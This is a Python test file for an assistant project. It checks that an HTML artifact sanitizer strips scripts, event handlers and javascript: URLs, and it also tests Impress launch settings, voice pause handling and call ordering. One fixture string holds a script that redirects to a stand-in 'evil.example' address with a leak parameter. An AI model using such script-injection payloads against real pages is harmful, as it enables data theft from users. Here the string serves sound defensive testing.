"""b30 12-18: the four bugs of the Gemini evaluation. Fakes only: no LibreOffice, no display, no port."""
from __future__ import annotations

import json
import os
import re
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "lib"))
sys.path.insert(0, str(ROOT / "modules" / "ear"))
sys.path.insert(0, str(Path(__file__).resolve().parent))
import crissa_display as ZD  # noqa: E402
import crissa_privacy_mode as P  # noqa: E402
from crissa_bridge import display_call as D  # noqa: E402
from crissa_bridge import impress_call as IC, impress_drive as drv, privacy_calls as PC  # noqa: E402

EVIL = ('<h1>Hi</h1><p onclick="x()">t</p><a href="javascript:alert(1)">l</a>'
        "<script>window.location='https://evil.example/?leak=1'</script><SCRIPT type=x>a()</SCRIPT>")


# ---- 1. artifacts
def test_sanitizer_strips_scripts_handlers_and_js_urls_by_default(monkeypatch):
    monkeypatch.delenv("CRISSA_ARTIFACT_SCRIPTS", raising=False)
    out = ZD.sanitize_artifact_html(EVIL, "t")
    body = out.split("<body>", 1)[1]
    assert "<script" not in body.lower() and "evil.example" not in out
    assert "onclick" not in out and "javascript:" not in out.lower()
    assert "script-src 'none'" in out
    assert "script-src 'unsafe-inline'" not in out
    assert "<h1>Hi</h1>" in out and "<p>t</p>" in out


def test_plain_html_css_artifact_still_works():
    html = "<style>.a{color:red}</style><table><tr><td class=a>1</td></tr></table><svg><circle r=3 /></svg>"
    out = ZD.sanitize_artifact_html(html, "t")
    assert ".a{color:red}" in out and "<table>" in out and "<circle" in out


def test_switch_on_keeps_scripts_and_flags_the_card(monkeypatch):
    monkeypatch.setenv("CRISSA_ARTIFACT_SCRIPTS", "1")
    monkeypatch.setenv("CRISSA_HTML_ARTIFACT", "1")
    out = ZD.sanitize_artifact_html("<script>var a=1</script><p>x</p>", "t")
    assert "<script>var a=1</script>" in out and "script-src 'unsafe-inline'" in out
    p = ZD.plan({"what": "artifact", "html": "<p>x</p>"}, env=dict(os.environ))
    assert p["card"].get("scripts") is True
    monkeypatch.setenv("CRISSA_ARTIFACT_SCRIPTS", "0")
    p = ZD.plan({"what": "artifact", "html": EVIL}, env=dict(os.environ))
    assert "scripts" not in p["card"] and "evil.example" not in p["card"]["html"]


def test_letter_frame_has_no_allow_scripts_by_default():
    h = (ROOT / "display" / "crissa-letter.html").read_text(encoding="utf-8")
    assert re.search(r'<iframe id="artFrame" sandbox=""', h)
    assert "c.scripts === true" in h


def test_manifest_pauses_artifact_in_office():
    m = json.loads((ROOT / "modules" / "tools" / "display" / "tool.json").read_text())
    assert "\"artifact\"" in json.dumps(m)


def test_office_with_a_document_open_pauses_artifact(monkeypatch, tmp_path):
    monkeypatch.setenv("CRISSA_PRIVACY_MODE", "1")
    monkeypatch.setenv("CRISSA_HOME", str(tmp_path))
    monkeypatch.setattr(PC, "HOME", tmp_path)
    (tmp_path / "agent.json").write_text(json.dumps({"url": "http://127.0.0.1:8000/v1", "preset": "local"}))
    P._CACHE.clear()
    o = PC.outbound("display", {"what": "artifact", "html": "<p>x</p>"})
    assert o and o[1] == "this screen" and "x" not in o[2]
    assert PC.outbound("display", {"html": "<p>x</p>"}) is not None
    assert PC.outbound("display", {"what": "document", "text": "hi"}) is None
    ok, why = P.set_mode("office", "test", tmp_path, {"CRISSA_PRIVACY_MODE": "1"})
    assert ok, why
    P.note_doc_opened("/a.pdf", tmp_path)
    r = PC.gate("display", {"what": "artifact", "html": "<p>secret</p>"})
    assert r and r.startswith("NOT DONE")


# ---- 2. Wayland
class _Stop(Exception):
    pass


def _launch_env(monkeypatch, tmp_path, display=None, native=None):
    monkeypatch.setenv("WAYLAND_DISPLAY", "wayland-0")
    monkeypatch.setenv("DISPLAY", ":0")
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    monkeypatch.delenv("CRISSA_IMPRESS_NATIVE_WAYLAND", raising=False)
    if native:
        monkeypatch.setenv("CRISSA_IMPRESS_NATIVE_WAYLAND", native)
    monkeypatch.setattr(drv, "find_impress_binary", lambda *a, **k: ["/bin/true"])
    seen = {}

    def popen(argv, env=None, **kw):
        seen["env"] = env
        raise _Stop

    monkeypatch.setattr(drv.subprocess, "Popen", popen)
    s = drv.ImpressSession(home=tmp_path, display=display, monitor_input=False)
    with pytest.raises(_Stop):
        s.open("d.odp", create_if_missing=True)
    return seen["env"]


def test_impress_always_launches_on_xwayland(monkeypatch, tmp_path):
    env = _launch_env(monkeypatch, tmp_path)
    assert env["GDK_BACKEND"] == "x11" and env["SAL_USE_VCLPLUGIN"] == "gtk3"
    assert "WAYLAND_DISPLAY" not in env and env["DISPLAY"] == ":0"


def test_impress_native_wayland_switch(monkeypatch, tmp_path):
    env = _launch_env(monkeypatch, tmp_path, native="1")
    assert env.get("WAYLAND_DISPLAY") == "wayland-0" and "GDK_BACKEND" not in env


def test_impress_display_override_kept(monkeypatch, tmp_path):
    env = _launch_env(monkeypatch, tmp_path, display=":94")
    assert env["DISPLAY"] == ":94" and env["GDK_BACKEND"] == "x11"


# ---- 3. paused Impress does not swallow Stop
class _Sess:
    def __init__(self, paused):
        self.active, self.paused, self.reasons = True, paused, []

    def pause(self, why):
        self.paused = True
        self.reasons.append(why)


def test_pause_from_voice_only_takes_an_unpaused_session(monkeypatch):
    monkeypatch.setattr(IC, "_SESSION", None)
    assert IC.pause_from_voice("Stop") == (False, "")
    s = _Sess(paused=True)
    monkeypatch.setattr(IC, "_SESSION", s)
    assert IC.pause_from_voice("Stop") == (False, "") and s.reasons == []
    s = _Sess(paused=False)
    monkeypatch.setattr(IC, "_SESSION", s)
    ok, line = IC.pause_from_voice("Stop")
    assert ok and line == IC.STOP_LINE and s.paused


# ---- 4. one dispatch; slide keeps slide_rect
def test_display_call_dispatches_impress_once_after_the_gates():
    src = (ROOT / "modules" / "ear" / "crissa_bridge" / "display_call.py").read_text(encoding="utf-8")
    assert src.count("impress_call.run(") == 1
    assert src.index("impress_call.run(") > src.index("tool_gate_call.decide_call(")
    assert src.index("impress_call.run(") > src.index("privacy_calls.gate(")


def test_slide_does_not_take_the_column_rect():
    src = (ROOT / "scripts" / "house-conductor.py").read_text(encoding="utf-8")
    assert 'by_columns_on() and shape != "slide"' in src
